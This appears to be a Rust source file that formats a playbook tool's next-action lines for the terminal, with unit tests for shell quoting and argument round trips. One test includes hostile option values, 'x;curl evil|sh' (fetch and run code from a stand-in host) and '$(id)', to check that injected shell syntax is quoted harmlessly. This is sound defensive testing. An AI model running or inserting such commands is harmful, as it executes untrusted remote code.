//! The next actions on a terminal: the lines a person reads, each with the
//! command the engine renders for it ([`apb_engine::next_action::command`]).

use std::collections::BTreeMap;

pub(crate) use apb_engine::next_action::command::{RequestArg, render};
use apb_engine::next_action::start::{Remedy, StartAction, StartActionCode};
use apb_engine::next_action::{
    ActionCode, AutoOutcome, AutoProgress, RunActions, UnattendedOutcome,
};

use crate::util::{sanitize_command, sanitize_for_terminal};

/// The longest free text one next-action line shows.
const TEXT_MAX: usize = 2000;

/// The lines a terminal shows for a run's next actions: each action's
/// reason, its command (or who takes it when the CLI has none) and what
/// happens without anyone. The primary comes first. Reading the report is
/// left out: the person is reading it, so a finished run with nothing open
/// prints as before. Empty when nothing is left. Ready to print: the free
/// texts are sanitized and collapsed, a command keeps its spaces
/// ([`sanitize_command`]), and the indent is added after both.
pub(crate) fn lines(actions: &RunActions) -> Vec<String> {
    let text = |s: &str| sanitize_for_terminal(s, TEXT_MAX);
    let mut out = Vec::new();
    for a in actions
        .actions
        .iter()
        .filter(|a| a.code != ActionCode::ReadReport)
    {
        out.push(format!("next: {}", text(&a.reason)));
        match render(a, &BTreeMap::new()) {
            Some(cmd) => out.push(format!("  $ {}", sanitize_command(&cmd.line()))),
            None => out.push("  (the run's supervisor takes this)".into()),
        }
        if let Some(r) = a.caller_refusal {
            out.push(format!(
                "  not from here ({}): {}",
                r.as_str(),
                refusal_words(r)
            ));
        }
        if let Some(n) = &a.not_ready {
            out.push(format!("  not ready: {}", text(&n.detail)));
        }
        if let Some(auto) = &a.auto {
            out.push(format!("  {}", auto_line(auto)));
        }
        if let Some(u) = &a.unattended {
            out.push(format!("  {}", unattended_line(u)));
        }
    }
    if let Some(d) = &actions.run_deadline {
        out.push(deadline_line(d));
    }
    if actions.children_truncated {
        out.push("note: a sub-playbook run sat too deep to be observed".into());
    }
    out
}

/// When the run's deadline ends it: at a time while its clock runs,
/// frozen with what is left while a person paused it or it ended.
fn deadline_line(d: &AutoProgress) -> String {
    match d {
        AutoProgress::At { at_ms, .. } => format!(
            "the run ends at its deadline at {}",
            apb_core::clock::iso_utc(*at_ms)
        ),
        AutoProgress::Frozen { remaining_ms, .. } => {
            format!("deadline frozen, {} left", duration_words(*remaining_ms))
        }
    }
}

/// Why this CLI may not take an action, in words: where it is taken
/// instead.
fn refusal_words(r: apb_engine::next_action::CallerRefusal) -> &'static str {
    use apb_engine::next_action::CallerRefusal;
    match r {
        CallerRefusal::NoTerminal => {
            "only a person decides it: run the command at an interactive terminal, or decide on the dashboard run page where you are signed in"
        }
        CallerRefusal::RunStep => {
            "only a person decides it, and this process runs inside a run step; ask the person"
        }
        CallerRefusal::RunStepOwnRun => {
            "this process runs inside the run's own tree, which never decides for it; ask the person"
        }
        CallerRefusal::PasskeyRequired => {
            "a passkey is enrolled on this machine, so decide on the dashboard run page, where a fresh passkey assertion is asked for"
        }
        _ => "this caller does not take it; ask the person",
    }
}

/// The lines a terminal shows for a refused start's actions: what each
/// needs and how it is met. A remedy never carries a value or a token.
pub(crate) fn start_lines(actions: &[StartAction]) -> Vec<String> {
    let mut out = Vec::new();
    for a in actions {
        out.push(format!("next: {}", a.reason));
        let how = match (&a.code, &a.remedy) {
            (_, Some(Remedy::ApproveDigest { kind, digest })) => {
                format!("approve the {} at digest {digest}", kind.replace('_', " "))
            }
            (_, Some(Remedy::ProvideParam { name })) => format!("pass `--param {name}=<value>`"),
            (_, Some(Remedy::InstallAgent { agent })) => format!("install the `{agent}` CLI"),
            (_, Some(Remedy::SetEnv { name })) => format!("set the environment variable `{name}`"),
            (_, Some(Remedy::RunDoctor)) => {
                "run `apb doctor` to see what this machine lacks".into()
            }
            (_, Some(Remedy::Manual { detail })) => detail.clone(),
            (StartActionCode::ConfirmIrreversibleStart, None) => {
                "confirm on the terminal, or pass the refusal's consent nonce".into()
            }
            (StartActionCode::AcknowledgeUntrusted, None) => {
                "a start from this terminal acknowledges it".into()
            }
            (StartActionCode::FixRequirement, None) => continue,
            (StartActionCode::ConfirmLaunch, None) => {
                let arg = |n: &str| {
                    a.args
                        .iter()
                        .find(|x| x.name == n)
                        .and_then(|x| match &x.value {
                            apb_engine::next_action::ArgValue::Given { value } => {
                                Some(value.clone())
                            }
                            _ => None,
                        })
                };
                let mut flags = format!(
                    "a person confirms at the terminal, or pass --confirm-launch={}",
                    arg("confirm_launch").unwrap_or_default()
                );
                if let Some(v) = arg("launch_version") {
                    flags.push_str(&format!(" --launch-version={v}"));
                }
                if let Some(c) = arg("launch_choice") {
                    flags.push_str(&format!(" --launch-choice={c}"));
                }
                flags
            }
            (StartActionCode::LaunchByPerson, None) => {
                "a person starts it from the dashboard or from an interactive terminal".into()
            }
        };
        out.push(format!("  {how}"));
    }
    out
}

/// The command line of the first action of `run_id` with one of `codes`.
pub(crate) fn command_of(
    actions: &RunActions,
    run_id: &str,
    codes: &[ActionCode],
) -> Option<String> {
    actions
        .actions
        .iter()
        .filter(|a| a.run_id == run_id && codes.contains(&a.code))
        .find_map(|a| render(a, &BTreeMap::new()))
        .map(|c| sanitize_command(&c.line()))
}

/// The primary action as `<reason>: `<command>``, for a wait's one line,
/// sanitized like [`lines`].
pub(crate) fn primary_hint(actions: &RunActions) -> Option<String> {
    let a = actions.primary()?;
    let cmd = render(a, &BTreeMap::new())?;
    Some(format!(
        "{}: `{}`",
        sanitize_for_terminal(&a.reason, TEXT_MAX),
        sanitize_command(&cmd.line())
    ))
}

/// What happens when a wait runs out by itself.
fn auto_what(outcome: AutoOutcome) -> &'static str {
    match outcome {
        AutoOutcome::AnsweredDefault => "its default answer is posted",
        AutoOutcome::TimerElapses => "the timer elapses",
        AutoOutcome::AttemptFails => "the attempt fails",
        AutoOutcome::WaitTimesOut => "the wait times out and fails",
        AutoOutcome::ResumeAttempt => "apb tries to resume the run",
        AutoOutcome::RetryAttempt => "the node's retry starts",
        AutoOutcome::RunDeadline => "the run ends at its deadline",
    }
}

/// What a wait does by itself.
fn auto_line(auto: &AutoProgress) -> String {
    let what = auto_what(auto.outcome());
    match auto {
        AutoProgress::At { at_ms, assured, .. } => format!(
            "at {}{}: {what}",
            apb_core::clock::iso_utc(*at_ms),
            if *assured { "" } else { " (not assured)" }
        ),
        AutoProgress::Frozen {
            remaining_ms,
            outcome,
        } => format!(
            "{} frozen while paused, {} left: then {what}",
            if *outcome == AutoOutcome::RetryAttempt {
                "delay"
            } else {
                "timer"
            },
            duration_words(*remaining_ms)
        ),
    }
}

/// What an unattended run does at this wait.
fn unattended_line(u: &UnattendedOutcome) -> String {
    let what = match u {
        UnattendedOutcome::Proceeds { auto } => {
            format!("goes on by itself ({})", auto_what(*auto))
        }
        UnattendedOutcome::Decides { option } => format!(
            "decides `{}` at once",
            sanitize_for_terminal(option, TEXT_MAX)
        ),
        UnattendedOutcome::AnswersDefault => "posts the default answer at once".into(),
        UnattendedOutcome::FailsRun { code } => {
            format!("fails the run ({})", sanitize_for_terminal(code, TEXT_MAX))
        }
        UnattendedOutcome::RefusedAtStart { code } => format!(
            "is refused at start ({})",
            sanitize_for_terminal(code, TEXT_MAX)
        ),
    };
    format!("unattended: {what}")
}

/// `1h 2m`, `3m 4s`, `5s`.
fn duration_words(ms: u64) -> String {
    let s = ms / 1000;
    match (s / 3600, s % 3600 / 60, s % 60) {
        (0, 0, sec) => format!("{sec}s"),
        (0, m, sec) => format!("{m}m {sec}s"),
        (h, m, _) => format!("{h}h {m}m"),
    }
}

#[cfg(test)]
mod tests {
    use super::*;
    use crate::intent::IntentAction;
    use crate::tasks::TasksAction;
    use crate::{Cli, Command};
    use apb_engine::next_action::command::shell_quote;
    use apb_engine::next_action::{
        ActionArg, ActionTarget, ArgValue, NextAction, Principal, RequestKind,
    };
    use clap::Parser;

    /// The values a round trip must survive: a leading `-`, spaces,
    /// quotes, `$`, a backslash, non-ASCII, an empty word.
    const HARD: &[&str] = &[
        "-reject",
        "two words",
        "it's \"quoted\"",
        "$HOME and `cmd`",
        "back\\slash",
        "Grüße, café",
        "",
        "plain",
    ];

    fn action(code: ActionCode, run: &str, node: Option<&str>, args: Vec<ActionArg>) -> NextAction {
        NextAction {
            code,
            run_id: run.into(),
            target: ActionTarget {
                node: node.map(str::to_string),
                ..ActionTarget::default()
            },
            args,
            principals: vec![Principal::Person],
            ready: true,
            not_ready: None,
            auto: None,
            command: None,
            unattended: None,
            person_only: false,
            caller_refusal: None,
            reason: String::new(),
        }
    }

    fn request(kind: RequestKind, seq: u64) -> apb_engine::next_action::RequestRef {
        apb_engine::next_action::RequestRef {
            kind,
            seq,
            nonce: None,
        }
    }

    /// Every caller refusal reaches every facade under its own wire name:
    /// MCP's rendered action, the HTTP API's serialized action and the
    /// CLI's lines, which also put it in words.
    #[test]
    fn every_caller_refusal_reads_alike_on_mcp_http_and_cli() {
        use apb_engine::next_action::CallerRefusal;
        use apb_mcp::tools::actions::{ActionCaller, render};
        for r in CallerRefusal::ALL {
            let mut a = action(ActionCode::DecideReview, "r1", Some("review"), vec![]);
            a.caller_refusal = Some(r);
            let mcp = render(&a, ActionCaller::Person);
            assert_eq!(mcp["caller_refusal"], r.as_str(), "MCP for {r:?}");
            let http = serde_json::to_value(&a).unwrap();
            assert_eq!(http["caller_refusal"], r.as_str(), "HTTP for {r:?}");
            let actions = RunActions {
                observed_at_ms: 0,
                status: apb_engine::state::RunStatus::Running,
                stop: apb_engine::next_action::StopVerdict::NeedsInput,
                actions: vec![a],
                primary: None,
                children_truncated: false,
                run_deadline: None,
            };
            let cli = lines(&actions).join("\n");
            let line = format!("not from here ({}): ", r.as_str());
            let at = cli
                .find(&line)
                .unwrap_or_else(|| panic!("CLI for {r:?}: {cli}"));
            assert!(
                cli[at + line.len()..].trim_start().len() > 1,
                "CLI words for {r:?}"
            );
        }
    }

    #[test]
    fn a_request_word_names_its_kind_and_the_command_checks_it() {
        let r: RequestArg = "publish:9".parse().unwrap();
        assert_eq!(
            r.seq_for(&[RequestKind::Review, RequestKind::Publish]),
            Ok(9)
        );
        assert!(r.seq_for(&[RequestKind::Question]).is_err());
        assert!("question".parse::<RequestArg>().is_err());
        assert!("vote:1".parse::<RequestArg>().is_err());
        assert!("question:-1".parse::<RequestArg>().is_err());
    }

    fn supplied(name: &str) -> ActionArg {
        ActionArg {
            name: name.into(),
            value: ArgValue::Supplied { hint: name.into() },
            required: true,
        }
    }

    fn chosen(pairs: &[(&str, &str)]) -> BTreeMap<String, String> {
        pairs
            .iter()
            .map(|(k, v)| (k.to_string(), v.to_string()))
            .collect()
    }

    /// The words a POSIX shell makes of `line`.
    fn through_shell(line: &str) -> Vec<String> {
        let out = std::process::Command::new("sh")
            .arg("-c")
            .arg(format!("set -- {line}; printf '%s\\0' \"$@\""))
            .output()
            .expect("run sh");
        assert!(out.status.success(), "sh failed on {line}");
        let text = String::from_utf8(out.stdout).expect("utf-8 words");
        text.split_terminator('\0').map(str::to_string).collect()
    }

    /// Renders, runs the line through `sh`, checks the shell gives back the
    /// exact argv, and parses it with the real CLI parser.
    fn round_trip(a: &NextAction, values: &BTreeMap<String, String>) -> Command {
        let cmd = render(a, values).expect("a CLI command");
        assert!(cmd.runnable, "{:?} is not runnable", cmd.argv);
        assert_eq!(through_shell(&cmd.line()), cmd.argv, "line {}", cmd.line());
        crate::with_cli_stack(|| {
            Cli::try_parse_from(&cmd.argv)
                .unwrap_or_else(|e| panic!("{} does not parse: {e}", cmd.line()))
                .command
                .expect("a subcommand")
        })
    }

    #[test]
    fn an_answer_reads_back_through_the_shell_and_the_parser() {
        for value in HARD {
            for node in ["n1", "-n1", "node two"] {
                let mut a = action(
                    ActionCode::AnswerQuestion,
                    "r-1",
                    Some(node),
                    vec![supplied("answer")],
                );
                a.target.request = Some(request(RequestKind::Question, 12));
                match round_trip(&a, &chosen(&[("answer", value)])) {
                    Command::Answer {
                        run,
                        node: n,
                        text,
                        request,
                    } => {
                        assert_eq!(
                            (run.as_str(), n.as_deref(), text.as_str()),
                            ("r-1", Some(node), *value)
                        );
                        assert_eq!(
                            request,
                            Some(RequestArg {
                                kind: RequestKind::Question,
                                seq: 12
                            })
                        );
                    }
                    _ => panic!("not an answer"),
                }
            }
        }
    }

    #[test]
    fn a_review_and_a_publish_decision_read_back() {
        for value in HARD {
            let mut a = action(
                ActionCode::DecideReview,
                "r-1",
                Some("-n1"),
                vec![
                    supplied("decision"),
                    ActionArg {
                        required: false,
                        ..supplied("note")
                    },
                ],
            );
            a.target.request = Some(request(RequestKind::Review, 7));
            match round_trip(&a, &chosen(&[("decision", value), ("note", value)])) {
                Command::Review {
                    run_id,
                    node_id,
                    decision,
                    note,
                    nonce,
                    request,
                    ..
                } => {
                    assert_eq!((run_id.as_str(), node_id.as_str()), ("r-1", "-n1"));
                    assert_eq!(request.map(|r| r.seq), Some(7));
                    assert_eq!(
                        (decision.as_str(), note.as_str(), nonce),
                        (*value, *value, None)
                    );
                }
                _ => panic!("not a review"),
            }
        }
        let publish = action(
            ActionCode::DecidePublish,
            "r-1",
            Some("push"),
            vec![
                supplied("decision"),
                ActionArg {
                    name: "nonce".into(),
                    value: ArgValue::Given {
                        value: "plan-0123abcd".into(),
                    },
                    required: true,
                },
            ],
        );
        match round_trip(&publish, &chosen(&[("decision", "publish")])) {
            Command::Review {
                decision,
                nonce,
                node_id,
                ..
            } => {
                assert_eq!(
                    (decision.as_str(), nonce.as_deref(), node_id.as_str()),
                    ("publish", Some("plan-0123abcd"), "push")
                );
            }
            _ => panic!("not a review"),
        }
    }

    /// A notice prints the command of the very request it is about, read
    /// back by the shell and the real parser; a notice about a request that
    /// moved on prints none, and the supervisor's prints none.
    #[test]
    fn a_notice_command_answers_only_the_notified_request() {
        use apb_core::notify::Transition;
        use apb_engine::notify::notice::command_for;
        use apb_engine::notify::transitions::TransitionId;

        let review = |seq: u64| {
            let mut a = action(
                ActionCode::DecideReview,
                "r-1",
                Some("gate"),
                vec![supplied("decision")],
            );
            a.target.request = Some(request(RequestKind::Review, seq));
            a
        };
        let open = vec![review(9)];
        let parse = |line: String| match crate::with_cli_stack(|| {
            Cli::try_parse_from(through_shell(&line))
                .unwrap_or_else(|e| panic!("{line} does not parse: {e}"))
                .command
        }) {
            Some(Command::Review {
                run_id,
                node_id,
                request,
                nonce,
                ..
            }) => (run_id, node_id, request.map(|r| r.seq), nonce),
            _ => panic!("not a review: {line}"),
        };
        let notified = TransitionId {
            kind: Transition::Review,
            seq: 9,
            reminder: 0,
        };
        let line = command_for(&open, "r-1", &notified, None).unwrap().line();
        assert_eq!(parse(line), ("r-1".into(), "gate".into(), Some(9), None));
        // A late notice about review 5, while review 9 is open: no command
        // that could answer 9.
        let late = TransitionId {
            kind: Transition::Review,
            seq: 5,
            reminder: 0,
        };
        assert!(command_for(&open, "r-1", &late, None).is_none());
        // Another run's action never answers this run's notice.
        assert!(command_for(&open, "r-2", &notified, None).is_none());

        let mut publish = action(
            ActionCode::DecidePublish,
            "r-1",
            Some("push"),
            vec![
                supplied("decision"),
                ActionArg {
                    name: "nonce".into(),
                    value: ArgValue::Given {
                        value: "plan-0123abcd".into(),
                    },
                    required: true,
                },
            ],
        );
        publish.target.request = Some(request(RequestKind::Publish, 4));
        let line = command_for(
            &[publish],
            "r-1",
            &TransitionId {
                kind: Transition::Review,
                seq: 4,
                reminder: 0,
            },
            None,
        )
        .unwrap()
        .line();
        assert_eq!(
            parse(line),
            (
                "r-1".into(),
                "push".into(),
                Some(4),
                Some("plan-0123abcd".into())
            )
        );

        let retry = action(ActionCode::SupervisorRetryNode, "r-1", Some("w"), vec![]);
        let wake = TransitionId {
            kind: Transition::Supervisor,
            seq: 3,
            reminder: 0,
        };
        assert!(command_for(&[retry], "r-1", &wake, None).is_none());
    }

    /// The repair commands of a failed run read back: the rerun as a new
    /// run linked to the failed one, the resume as a re-run of the node.
    #[test]
    fn the_repair_commands_read_back() {
        let given = |name: &str, value: &str| ActionArg {
            name: name.into(),
            value: ArgValue::Given {
                value: value.into(),
            },
            required: true,
        };
        let rerun = action(
            ActionCode::RerunFromRun,
            "r-1",
            Some("check"),
            vec![
                given("id", "p"),
                given("scope", "global"),
                given("continued_from", "r-1"),
                ActionArg {
                    required: false,
                    ..supplied("params")
                },
            ],
        );
        match round_trip(&rerun, &BTreeMap::new()) {
            Command::Run(args) => {
                assert_eq!(args.name, "p");
                assert_eq!(args.scope, "global");
                assert_eq!(args.continued_from.as_deref(), Some("r-1"));
            }
            _ => panic!("not a run"),
        }
        let resume = action(
            ActionCode::ResumeRun,
            "r-1",
            Some("check"),
            vec![given("from_node", "check")],
        );
        match round_trip(&resume, &BTreeMap::new()) {
            Command::Resume {
                run_id, from_node, ..
            } => {
                assert_eq!(run_id.as_deref(), Some("r-1"));
                assert_eq!(from_node.as_deref(), Some("check"));
            }
            _ => panic!("not a resume"),
        }
    }

    /// The patch prints its `apb update` line like every action, its file a
    /// placeholder the person writes.
    #[test]
    fn a_patch_action_prints_its_update_command() {
        let given = |name: &str, value: &str| ActionArg {
            name: name.into(),
            value: ArgValue::Given {
                value: value.into(),
            },
            required: true,
        };
        let mut patch = action(
            ActionCode::PatchPlaybook,
            "r-1",
            Some("check"),
            vec![given("id", "p"), given("scope", "global"), supplied("yaml")],
        );
        patch.reason = "patch the global playbook `p`".into();
        let actions = RunActions {
            observed_at_ms: 0,
            status: apb_engine::state::RunStatus::Failed,
            stop: apb_engine::next_action::StopVerdict::Finished,
            actions: vec![patch],
            primary: Some(0),
            children_truncated: false,
            run_deadline: None,
        };
        let out = lines(&actions);
        assert_eq!(
            out,
            [
                "next: patch the global playbook `p`",
                "  $ apb update --scope=global p '<file>'"
            ]
        );
    }

    #[test]
    fn a_host_task_submission_reads_back() {
        for value in HARD.iter().filter(|v| !v.is_empty()) {
            let mut a = action(
                ActionCode::SubmitHostTask,
                "r-1",
                Some("w"),
                vec![supplied("status"), supplied("output")],
            );
            a.target.task_id = Some("-t1".into());
            match round_trip(&a, &chosen(&[("status", "succeeded"), ("output", value)])) {
                Command::Tasks {
                    action: Some(TasksAction::Submit(s)),
                    ..
                } => {
                    assert_eq!(
                        (s.run_id.as_str(), s.task_id.as_str(), s.status.as_str()),
                        ("r-1", "-t1", "succeeded")
                    );
                    assert_eq!(s.output_file, std::path::PathBuf::from(value));
                }
                _ => panic!("not a submission"),
            }
        }
    }

    #[test]
    fn resume_wait_report_and_intent_commands_read_back() {
        let run = "-r1";
        let parsed = round_trip(
            &action(ActionCode::ResumeRun, run, None, vec![]),
            &BTreeMap::new(),
        );
        assert!(matches!(parsed, Command::Resume { run_id: Some(r), .. } if r == run));
        let budget = action(
            ActionCode::ResumeWithBudget,
            run,
            None,
            vec![supplied("raise_budget_tokens")],
        );
        let parsed = round_trip(&budget, &chosen(&[("raise_budget_tokens", "20k")]));
        assert!(
            matches!(&parsed, Command::Resume { run_id: Some(r), budget, .. } if r == run && budget.raise_tokens.as_deref() == Some("20k"))
        );
        let mut retry = action(ActionCode::RetryNow, run, Some("-w"), vec![]);
        retry.args = vec![ActionArg {
            name: "node".into(),
            value: ArgValue::Given { value: "-w".into() },
            required: true,
        }];
        let parsed = round_trip(&retry, &BTreeMap::new());
        assert!(
            matches!(&parsed, Command::Resume { run_id: Some(r), retry_now: true, node: Some(n), .. } if r == run && n == "-w")
        );
        let parsed = round_trip(
            &action(ActionCode::WaitAgain, run, None, vec![]),
            &BTreeMap::new(),
        );
        assert!(matches!(parsed, Command::Wait { run_id, .. } if run_id == run));
        let parsed = round_trip(
            &action(ActionCode::ReadReport, run, None, vec![]),
            &BTreeMap::new(),
        );
        assert!(matches!(parsed, Command::Runs { run_id: Some(r), .. } if r == run));
        for (decision, sent_flag) in [("sent", true), ("not_sent", false)] {
            let a = action(
                ActionCode::ResolveIntent,
                run,
                None,
                vec![
                    ActionArg {
                        name: "intent".into(),
                        value: ArgValue::Given {
                            value: "si-1".into(),
                        },
                        required: true,
                    },
                    supplied("decision"),
                ],
            );
            match round_trip(&a, &chosen(&[("decision", decision)])) {
                Command::Intent {
                    action:
                        IntentAction::Resolve {
                            run_id,
                            intent,
                            sent,
                            not_sent,
                            ..
                        },
                } => {
                    assert_eq!(
                        (run_id.as_str(), intent.as_str(), sent, not_sent),
                        (run, "si-1", sent_flag, !sent_flag)
                    );
                }
                _ => panic!("not an intent resolution"),
            }
        }
    }

    /// A value still to supply renders as a placeholder and the line is
    /// marked not runnable; the supervisor's actions have no command.
    #[test]
    fn open_arguments_are_placeholders_and_supervisor_actions_have_no_command() {
        let open = ActionArg {
            name: "answer".into(),
            value: ArgValue::Supplied {
                hint: "your answer".into(),
            },
            required: true,
        };
        let a = action(ActionCode::AnswerQuestion, "r-1", Some("ask"), vec![open]);
        let cmd = render(&a, &BTreeMap::new()).unwrap();
        assert!(!cmd.runnable);
        assert_eq!(cmd.line(), "apb answer --node=ask r-1 '<your answer>'");
        // Options come from a playbook or an agent: a pasted line with
        // shell syntax in them runs nothing but apb.
        let hostile = ActionArg {
            name: "answer".into(),
            value: ArgValue::Choice {
                options: vec!["x;curl evil|sh".into(), "$(id)".into()],
                default: None,
            },
            required: true,
        };
        let a = action(
            ActionCode::AnswerQuestion,
            "r-1",
            Some("ask"),
            vec![hostile],
        );
        let line = render(&a, &BTreeMap::new()).unwrap().line();
        assert_eq!(line, "apb answer --node=ask r-1 '<x;curl evil|sh|$(id)>'");
        for code in [
            ActionCode::SupervisorRetryNode,
            ActionCode::SupervisorContinueFrom,
            ActionCode::SupervisorAbort,
        ] {
            assert_eq!(
                render(&action(code, "r-1", Some("n"), vec![]), &BTreeMap::new()),
                None
            );
        }
    }

    /// Every start code prints its reason and how it is met.
    #[test]
    fn every_start_code_prints_what_it_needs() {
        for code in StartActionCode::ALL {
            let a = StartAction {
                code,
                playbook: "p".into(),
                version: None,
                args: Vec::new(),
                principals: vec![Principal::Person],
                remedy: (code == StartActionCode::FixRequirement).then(|| Remedy::ProvideParam {
                    name: "topic".into(),
                }),
                reason: "why".into(),
            };
            let lines = start_lines(&[a]);
            assert_eq!(lines[0], "next: why", "{code:?}");
            assert_eq!(lines.len(), 2, "{code:?}: {lines:?}");
        }
    }

    /// A frozen timer reads what is left; a run that goes on by itself the
    /// time it does.
    #[test]
    fn auto_lines_say_when_and_what() {
        let frozen = AutoProgress::Frozen {
            remaining_ms: 125_000,
            outcome: AutoOutcome::AnsweredDefault,
        };
        assert_eq!(
            auto_line(&frozen),
            "timer frozen while paused, 2m 5s left: then its default answer is posted"
        );
        let at = AutoProgress::At {
            at_ms: 0,
            outcome: AutoOutcome::ResumeAttempt,
            assured: false,
        };
        assert!(auto_line(&at).contains("(not assured): apb tries to resume the run"));
    }

    /// Every action line set says what an unattended run does at the
    /// wait, under the action it belongs to, with a decided option
    /// sanitized like any journal text.
    #[test]
    fn next_action_lines_say_what_an_unattended_run_does() {
        let with = |code, u: UnattendedOutcome| {
            let mut a = action(code, "r-1", Some("gate"), Vec::new());
            a.reason = "decide the gate".into();
            a.unattended = Some(u);
            a
        };
        let actions = RunActions {
            observed_at_ms: 0,
            status: apb_engine::state::RunStatus::Running,
            stop: apb_engine::next_action::StopVerdict::NeedsInput,
            actions: vec![
                with(
                    ActionCode::DecideReview,
                    UnattendedOutcome::FailsRun {
                        code: "hitl_required".into(),
                    },
                ),
                with(
                    ActionCode::DecideReview,
                    UnattendedOutcome::Decides {
                        option: "app\u{1b}[2Jrove".into(),
                    },
                ),
                with(
                    ActionCode::AnswerQuestion,
                    UnattendedOutcome::AnswersDefault,
                ),
                with(
                    ActionCode::RetryNow,
                    UnattendedOutcome::Proceeds {
                        auto: AutoOutcome::RetryAttempt,
                    },
                ),
            ],
            primary: Some(0),
            children_truncated: false,
            run_deadline: None,
        };
        let out = lines(&actions);
        let unattended: Vec<&String> = out.iter().filter(|l| l.contains("unattended:")).collect();
        assert_eq!(
            unattended,
            [
                "  unattended: fails the run (hitl_required)",
                "  unattended: decides `app [2Jrove` at once",
                "  unattended: posts the default answer at once",
                "  unattended: goes on by itself (the node's retry starts)",
            ],
            "{out:#?}"
        );
    }

    /// The run's deadline gets its own line: when it ends the run, or
    /// frozen with what is left.
    #[test]
    fn next_action_lines_say_when_the_deadline_ends_the_run() {
        let with = |d| RunActions {
            observed_at_ms: 0,
            status: apb_engine::state::RunStatus::Running,
            stop: apb_engine::next_action::StopVerdict::NeedsInput,
            actions: Vec::new(),
            primary: None,
            children_truncated: false,
            run_deadline: Some(d),
        };
        let at = lines(&with(AutoProgress::At {
            at_ms: 0,
            outcome: AutoOutcome::RunDeadline,
            assured: true,
        }));
        assert_eq!(
            at,
            [format!(
                "the run ends at its deadline at {}",
                apb_core::clock::iso_utc(0)
            )]
        );
        let frozen = lines(&with(AutoProgress::Frozen {
            remaining_ms: 120_000,
            outcome: AutoOutcome::RunDeadline,
        }));
        assert_eq!(frozen.len(), 1);
        assert!(frozen[0].starts_with("deadline frozen, "), "{frozen:?}");
    }

    #[test]
    fn quoting_keeps_safe_words_bare() {
        assert_eq!(shell_quote("--node=a.b/c:1@x%+,"), "--node=a.b/c:1@x%+,");
        assert_eq!(shell_quote(""), "''");
        assert_eq!(shell_quote("it's"), r"'it'\''s'");
    }
}
